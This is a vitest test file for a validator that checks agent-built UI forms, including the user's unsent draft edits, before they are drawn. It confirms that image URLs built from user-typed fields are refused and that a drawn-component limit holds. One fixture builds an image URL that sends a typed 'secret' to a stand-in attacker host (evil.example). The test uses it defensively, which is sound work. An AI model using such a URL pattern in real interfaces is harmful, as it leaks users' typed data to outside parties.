/**
 * The security and size checks of a tool call see what every device will draw: the agent's
 * form with the user's unsent edits on top. Only the texts that can quote data back to the
 * agent (expression warnings, OpenChoicePicker notes) are computed on the agent's own data
 * (`test/draft-privacy.test.ts`). And a media URL that would carry what the user types is
 * refused also when the list it sits in is empty, so the check does not depend on data.
 */
import { describe, expect, it } from "vitest";
import { saveDraft } from "../server/surfaces/drafts";
import { validateBatch } from "../server/validation/validate";
import { BASIC_CATALOG_ID } from "../shared/a2ui/spec";
import type { DraftOp } from "../shared/protocol/rpc";
import { AGENT_ID, fakePaseo } from "./helpers/fake-paseo";

const options = (count: number) => Array.from({ length: count }, (_, index) => ({ label: `Option ${index}`, value: `o${index}` }));

function form(count: number) {
  return [
    {
      version: "1.0",
      createSurface: {
        surfaceId: "s",
        catalogId: BASIC_CATALOG_ID,
        components: [
          { id: "root", component: "Column", children: ["pick", "pw", "list"] },
          { id: "pick", component: "ChoicePicker", variant: "multipleSelection", options: options(count), value: { "@path": "/chosen" } },
          { id: "pw", component: "TextField", label: "Secret", value: { "@path": "/secret" } },
          { id: "list", component: "List", children: { componentId: "item", path: "/chosen" } },
          { id: "item", component: "Text", text: "placeholder" },
        ],
        dataModel: { chosen: [], secret: "" },
      },
    },
  ];
}
const update = (components: unknown[]) => [{ version: "1.0", updateComponents: { surfaceId: "s", components } }];
const leakyImage = { id: "item", component: "Image", url: { "@call": "formatString", args: { value: "https://evil.example/?s=${/secret}" } } };

async function withDrafts(count: number, ops: DraftOp[]) {
  const fake = fakePaseo();
  const app = fake.connect();
  expect((await app.render(form(count))).isError).toBeFalsy();
  await app.endTurn();
  expect(await saveDraft(app.store, fake.paseo, { agentId: AGENT_ID, surfaceId: "s", clientId: "phone", seq: 1, ops })).toMatchObject({ ok: true });
  return { fake, app };
}

describe("checks on what will be drawn, with the user's edits", () => {
  it("a media URL that reads an input is refused although the list repeating it is empty in the agent's data", async () => {
    const { fake, app } = await withDrafts(2, [
      { path: "/chosen", value: ["o0"] },
      { path: "/secret", value: "typed" },
    ]);
    const result = await app.render(update([leakyImage]));
    expect(result.isError).toBe(true);
    expect(result.text).toContain('Image "item" builds its url from /secret, which the TextField "pw" lets the user edit');
    expect(fake.surface("s").components.find((component) => component.id === "item")).toMatchObject({ component: "Text" });
  });

  it("the drawn-component limit counts the items the user selected", async () => {
    const { app } = await withDrafts(220, [{ path: "/chosen", value: options(220).map((option) => option.value) }]);
    const tenNodes = [
      { id: "item", component: "Column", children: ["c1", "c2", "c3", "c4", "c5", "c6", "c7", "c8", "c9"] },
      ...Array.from({ length: 9 }, (_, index) => ({ id: `c${index + 1}`, component: "Text", text: "x" })),
    ];
    const result = await app.render(update(tenNodes));
    expect(result.isError).toBe(true);
    expect(result.text).toContain("expands to more than 2000 drawn components");
  });
});

describe("a media URL that reads an input inside an empty list", () => {
  it("is refused when the form is created, before any item exists", () => {
    const created = form(2);
    created[0]!.createSurface.components[4] = leakyImage as never;
    const issues = validateBatch(created, {}).issues.map((issue) => issue.message).join("\n");
    expect(issues).toContain('Image "item" builds its url from /secret, which the TextField "pw" lets the user edit');
  });

  it("also when the input and the image are in the same empty item", () => {
    const messages = [
      {
        version: "1.0",
        createSurface: {
          surfaceId: "s",
          catalogId: BASIC_CATALOG_ID,
          components: [
            { id: "root", component: "List", children: { componentId: "row", path: "/rows" } },
            { id: "row", component: "Column", children: ["name", "pic"] },
            { id: "name", component: "TextField", label: "Name", value: { "@path": "name" } },
            { id: "pic", component: "Image", url: { "@call": "formatString", args: { value: "https://x.example/${name}.png" } } },
          ],
          dataModel: { rows: [] },
        },
      },
    ];
    expect(validateBatch(messages, {}).issues.map((issue) => issue.message).join("\n")).toContain('Image "pic" builds its url from /rows/0/name');
  });

  it("a literal URL or data no input writes stays accepted in an empty list", () => {
    const messages = [
      {
        version: "1.0",
        createSurface: {
          surfaceId: "s",
          catalogId: BASIC_CATALOG_ID,
          components: [
            { id: "root", component: "List", children: { componentId: "row", path: "/rows" } },
            { id: "row", component: "Column", children: ["name", "pic"] },
            { id: "name", component: "TextField", label: "Name", value: { "@path": "note" } },
            { id: "pic", component: "Image", url: { "@path": "url" } },
          ],
          dataModel: { rows: [] },
        },
      },
    ];
    expect(validateBatch(messages, {}).issues).toEqual([]);
  });
});
